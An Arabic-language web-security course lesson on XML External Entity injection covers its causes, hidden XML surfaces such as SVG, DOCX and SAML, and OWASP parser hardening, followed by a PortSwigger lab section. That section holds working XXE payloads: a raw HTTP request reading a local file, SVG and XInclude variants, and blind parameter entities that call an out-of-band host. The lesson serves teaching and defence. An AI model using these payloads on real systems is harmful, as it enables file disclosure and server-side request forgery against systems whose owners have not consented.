---
id: LSN-032
title: XML External Entity (XXE) Root Cause, Disabling DTDs, and Parser Hardening
level: 2
module: MOD-04
prereqs: [LSN-008, LSN-022, LSN-028]
concepts: [xxe, cwe-611, dtd, xinclude, xml-parser, ssrf, docx-svg]
labs: [LAB-010]
assessment: ASM-003
sources: [SRC-0023, SRC-0025, SRC-0033, SRC-0045, SRC-0063]
status: complete
verified: 2026-12-30
---

# `LSN-032`: حقن الكيانات الخارجية في `XML` (`XXE` — `CWE-611`)

بعد هذا الدرس ستستطيع شرح لماذا تدعم مواصفة `XML` ميزة **`DTD` والكيانات الخارجية (`External Entities`)**، ورصد المواضع الخفية التي يُعالج فيها `XML` (مثل `SOAP`, `SAML`, `SVG`, `DOCX`, `RSS`, أو قبول `application/xml` في `API`!)، وتطبيق الإعداد الصحيح لتعطيل `DTD` و`XInclude` وفق **`OWASP XXE Prevention`** (`SRC-0045`).

## الهدف التعليمي

يتخيل البعض أن `XXE` ثغرة "قديمة" اختفت مع انتشار `JSON`. الحقيقة أن عشرات الأنظمة المؤسسية لا تزال تقبل `XML` علنًا أو سرًا داخل ملفات `SVG` و`DOCX`/`XLSX` و`SAML` وواجهات `SOAP`، ومجرد تغيير `Content-Type` في بعض أطر العمل يفعّل محلّل `XML` تلقائيًا!

## المتطلبات

- إتمام [LSN-022](../../L1_core-web-vulns/L1-10_path-traversal-lfi/lesson.md) و[LSN-028](../../L1_core-web-vulns/L1-16_ssrf/lesson.md).

## الشرح النظري

### 1. ما هي الكيانات الخارجية؟ (`OWASP`, `SRC-0045`)

يسمح معيار `XML` بتعريف ما يُعرف بـ **`DTD` (`Document Type Definition`)** الذي يتيح تعريف كيانات (`Entities`) قد تُشير إلى مورد محلي أو رابط خارجي ليُجلَب ويُدرج محتواه داخل المستند. إذا استقبل محلل `XML` غير مُحصَّن مستندًا من مستخدم وحاول "حلّ" هذه الكيانات الخارجية (`Resolve External Entities`)، تظهر ثلاثة أخطار كبرى:
1. **قراءة ملفات محلية** من خادم التطبيق.
2. **تزوير طلبات الخادم (`SSRF`)** عبر إجبار المحلل على جلب روابط داخلية أو خارجية (`SRC-0033`).
3. **استنزاف الموارد (`Billion Laughs / Entity Expansion`)** وتعطيل الخدمة (`DoS`).

```mermaid
flowchart LR
    U["مستند XML / SVG / DOCX / SAML"] --> P{"هل المحلل يعطّل DTD والكيانات الخارجية و XInclude؟"}
    P -->|"لا (إعدادات افتراضية غير آمنة)"| BAD["قراءة ملفات محلية / SSRF / Entity Expansion"]
    P -->|"نعم (مثل defusedxml أو تعطيل DOCTYPE)"| GOOD["رفض DOCTYPE ومعالجة آمنة للبيانات فقط"]
```

### 2. أين يختبئ `XML` في التطبيقات الحديثة؟

| الموضع | لماذا قد يغفل عنه المطور؟ |
|---|---|
| `SOAP` وواجهات المؤسسات | تستخدم `XML` صراحةً في كل طلب |
| **`SVG` و`DOCX` / `XLSX` / `PPTX`** | ملفات Office الحديثة هي أرشيفات `ZIP` تحوي ملفات `XML` داخلها! |
| **`SAML` (`SSO`)** | مبني كليًا على `XML` وتوقيعاته (`LSN-040`) |
| **تحويل `Content-Type` في `APIs`** | بعض أطر العمل تقبل `application/xml` تلقائيًا على نقطة توقع المطور أنها `JSON` فقط |

### 3. الدفاع الموصى به (`SRC-0045`)

القاعدة الذهبية في ورقة `OWASP XXE Prevention`:
1. **تعطيل `DTD` ورفض إعلانات `DOCTYPE` بالكامل** متى أمكن.
2. **تعطيل الكيانات الخارجية (`External Entities`) و`External DTD` و`XInclude`**.
3. تقييد الوصول الخارجي أثناء التحقق من `XML Schema` و`XSLT` أيضًا.
4. **معاملة عدم دعم المحلّل لإعدادات التشديد كفشل تهيئة** لا الاستمرار بمعالجة `XML` غير موثوق.
5. **الانتقال لـ `JSON`** إن لم تكن ميزة `XML` مطلوبة أصلًا.

| اللغة | التوصية العملية الآمنة |
|---|---|
| `Python` | استخدام مكتبة **`defusedxml`** بدل المحللات القياسية غير المحصنة؛ وتجنب `resolve_entities=True` في `lxml` |
| `Java` | تفعيل خاصية `disallow-doctype-decl=true` وإيقاف `external-general-entities` و`external-parameter-entities` و`XInclude` |
| `.NET` | استخدام `XmlReader` مع `DtdProcessing.Prohibit` و`XmlResolver = null` |

### 3.1 تفاوت معالجة `XML` عند وجود ملفات `Office` مضغوطة

ملفات `DOCX` و`XLSX` و`PPTX` عبارة عن أرشيفات `ZIP` تضم بداخلها عدة مستندات `XML`. عند استخدام مكتبة معالجة مستندات غير محدثة أو غير محصّنة، قد يُحلّل أحد الملفات الداخلية بمحلل يسمح بالكيانات الخارجية دون علم المطور. لذلك يتعيّن تحديث مكتبات معالجة المستندات والتحقق من سجل إعدادات الأمان الخاص بها (`Safe Defaults`) أو عزل خدمة تحليل الملفات ضمن حاوية بلا شبكة صادرة (`Egress Block`).

## كيف تعمل الميزة طبيعيًا؟

يستقبل التطبيق ملف `XML` أو `DOCX` داخل معالج مخصص يرفض فورًا أي `DOCTYPE` أو `XInclude`، يقرأ فقط حقول البيانات المتوقعة عبر محلّل آمن مثل `defusedxml.ElementTree.fromstring()`، ويحد من حجم الملف وعمقه ومدة المعالجة.

## موضع الخلل وسببه

1. استخدام مكتبات `XML` ذات إعدادات افتراضية تسمح بـ `DTD` أو حل الكيانات الخارجية أو التوسع المتكرر.
2. نسيان أن `XInclude` وتقييم `XSLT` وتحقق `Schema` يمكنها أيضًا جلب موارد مستقلة عن `DTD`.
3. قبول `application/xml` دون حاجة فعلية على نقاط `API` مصممة لـ `JSON`.

## سيناريو واقعي (مفاهيمي)

منصة محاسبة استبدلت نموذج استيراد البيانات من `XML` إلى `JSON`، لكن إطار العمل بقي يسمح بمحلل `XML` لمجرد وصول `Content-Type: application/xml`! إضافةً لذلك، أضافت ميزة قراءة ملفات `XLSX` عبر مكتبة قديمة لم تعطّل الكيانات الخارجية. تعطيل `application/xml` غير المستخدم واستبدال محلل `XML` بمكتبة محصّنة (`defusedxml`/إلغاء `DOCTYPE`) يزيل الخطرين فورًا.

## طرق الاكتشاف (المصرح بها وغير المُدمّرة)

- **في مراجعة الكود (`CAP-01`):** ابحث عن `lxml`, `DocumentBuilderFactory`, `xml.etree`, `DOMDocument`, `XmlDocument`, وراجع هل تم تعطيل `DOCTYPE` و`external entities` و`XInclude`.
- **في المختبرات (`LAB-010`):** طبّق تمارين `PortSwigger XXE` داخل بيئة التدريب المعزولة.
- **ضابط سلامة:** لا تختبر كيانات توسع الموارد (`Billion Laughs / DoS`) ولا تسحب ملفات أسرار حقيقية على أنظمة الإنتاج؛ اقتصر على أقل تحقق مصرح به وفق `ROE`.

## خطوات التطبيق العملية وطلبات `XML` الخام (`LAB-010` — `PortSwigger`)

1. **مسبار `XXE` الكلاسيكي داخل المختبر (`Exploiting XXE using external entities to retrieve files`):**

```http
POST /product/stock HTTP/1.1
Host: lab.web-security-academy.net
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

*(في المختبر استبدل المسار بالملف المطلوب حسب نص المختبر؛ في البرامج الحية التزم بـ `OOB` غير مدمر عبر `Collaborator` أو `hostname` فقط إن سمحت سياسة `ROE`).*

2. **حيل تحويل الصيغة والسطوح الخفية التي تغفل عنها الأدوات الآلية:**
   - **تبديل `Content-Type`:** على أي نقطة `POST /api/...` تقبل `JSON`، جرّب تغيير `Content-Type: application/json` إلى `application/xml` وإرسال جسم `XML` مع `<!DOCTYPE>` في `Repeater`. كثير من أطر `Java/Spring` و`.NET` القديمة تفعّل محلل `XML` تلقائيًا!
   - **رفع ملف `SVG` (مثل مختبر `PortSwigger: Exploiting XXE via image file upload`):**
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```
   - **ملفات `DOCX`/`XLSX`:** فكّ ضغط `.docx` عبر `unzip`، عدّل `word/document.xml` بإدراج `ENTITY` يشير إلى نطاق `Collaborator` الخاص بك، ثم أعد ضغطه وارفع الملف لميزة "تحويل/معاينة المستند" — نفس نمط **`HackerOne #836877`** (استخراج `XXE` عبر ملف/بيانات `XMP` أو مستندات يُعالجها الخادم في الخلفية).
   - **`XInclude` (عندما لا تتحكم في الجذر الكامل للـ `XML` بل يُدمَج مدخلك داخل مستند `SOAP`):**
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/hostname"/>
</foo>
```
   - **`Blind XXE` عبر `Burp Collaborator` أو `Interactsh`:** إذا لم يعكس الخادم قيمة `&xxe;` في الاستجابة، استخدم كيانًا يطلب نطاقك الفريد `http://UNIQUE.oastify.com/probe` أو **Parameter Entity** (`<!ENTITY % xxe SYSTEM "http://UNIQUE.oastify.com/dtd"> %xxe;`) لرصد طلب `DNS`/`HTTP` وارد.

3. **مزالق `Triage` وحالات الحافة:**
   - إثبات `DNS lookup` وحده من `Blind XXE` قد يُصنَّف `Low/Medium`؛ للحصول على تصنيف دقيق في المختبر أو `BBP` (حسب `ROE`)، اربطه بملف `DTD` خارجي يؤكد قراءة بيانات محايدة أو `SSRF` فعلي داخل البنية المسموح اختبارها.
   - `XXE` عبر `SVG` لا يُعاد عرضه كصورة `rasterized` لا يُنتج نصًا مرئيًا؛ استعمل `Collaborator` لرصد استجابة المحلل الخادمي (`Apache Batik`, `libxml2`, `ImageMagick`).
   - **قائمة الصيّاد السريعة (`60-Second Checklist`) للسطوح المنسية:** عند رؤية رفع صورة رمزية أو استيراد `RSS`/`OPML`/`SAML`/`SOAP`/`XLS`/`PDF` أو نقطة `POST /api/...` قديمة بـ `Spring`/`Java`, اختبر **ثلاثًا معًا**: `Content-Type: application/xml`, ملف `SVG` يحمل `<!ENTITY>` نحو `Collaborator`, و`XInclude` داخل حقل نصي في رسائل `SOAP`؛ فكثيرًا ما يُحظَر `DOCTYPE` في الواجهة الأمامية وتنجو `XInclude` أو معالجة المستندات الخلفية (`Worker Queue`)!

## المختبر ورابطه وطريقة تشغيله

- **المختبر المرتبط:** `LAB-010` (`PortSwigger Academy — XXE`, `SRC-0063`). مجاني عن بُعد ولا يحتاج `Docker`.

## التمارين

نفّذ التمارين المتدرجة الأربعة في [exercises.md](exercises.md). الحلول المعزولة في [SOL-L2-04.md](../../../04_solutions/SOL-L2-04.md).

## معايير الأداء

يتحقق الأداء الجيد عندما تعرف كل المواضع الخفية للـ `XML` (`SVG`/`DOCX`/`SAML`/`Content-Type`)، وتطبق قواعد `OWASP` الأربع الكاملة لتعطيل `DTD` و`XInclude` و`XSLT`.

## الأخطاء الشائعة والتشابهات

| الخطأ الشائع | التصحيح الدقيق |
|---|---|
| الظن أن حذف `SYSTEM` بقائمة سوداء يمنع `XXE` | الحل هو تعطيل `DTD` والكيانات الخارجية و`XInclude` على مستوى المحلل نفسه |
| نسيان أن `XInclude` يعمل حتى مع تعطيل `DTD` | يجب تعطيل `XInclude` صراحةً أيضًا (`SRC-0045`) |
| إغفال ملفات `DOCX`/`SVG` لأنها "ليست `XML` صريحًا" | هي ملفات مبنية على `XML` داخليًا وتحتاج نفس التشديد |

## مصادر مرجعية محققة

- `SRC-0023`: [OWASP Top 10:2025](https://owasp.org/Top10/2025).
- `SRC-0033`: [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
- `SRC-0045`: [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet).
- `SRC-0063`: [PortSwigger Web Security Academy](https://portswigger.net/web-security/all-materials).

## شرط الإتقان القابل للقياس

تُعد متقنًا لهذا الدرس (`Hunting-First`) إذا استطعت: (1) حلّ مختبري **`XXE` الكلاسيكي** و**`SVG` أو `Blind XXE (OOB)`** في [LAB-010](../../../02_labs/remote/LAB-010/brief.md) (`Solved`) مع حفظ طلب `HTTP` الخام ودليل `Collaborator`/الاستجابة، (2) اختبار تبديل `Content-Type` و`XInclude` كفرضية فحص قياسية، (3) توثيق تقرير موجز يميّز بين `Classic` و`Blind XXE` *(خطوات تعطيل `DTD`/`XInclude` إضافة اختيارية +1)*، و(4) تحقيق `>= 4/5` في [self-check.md](self-check.md).
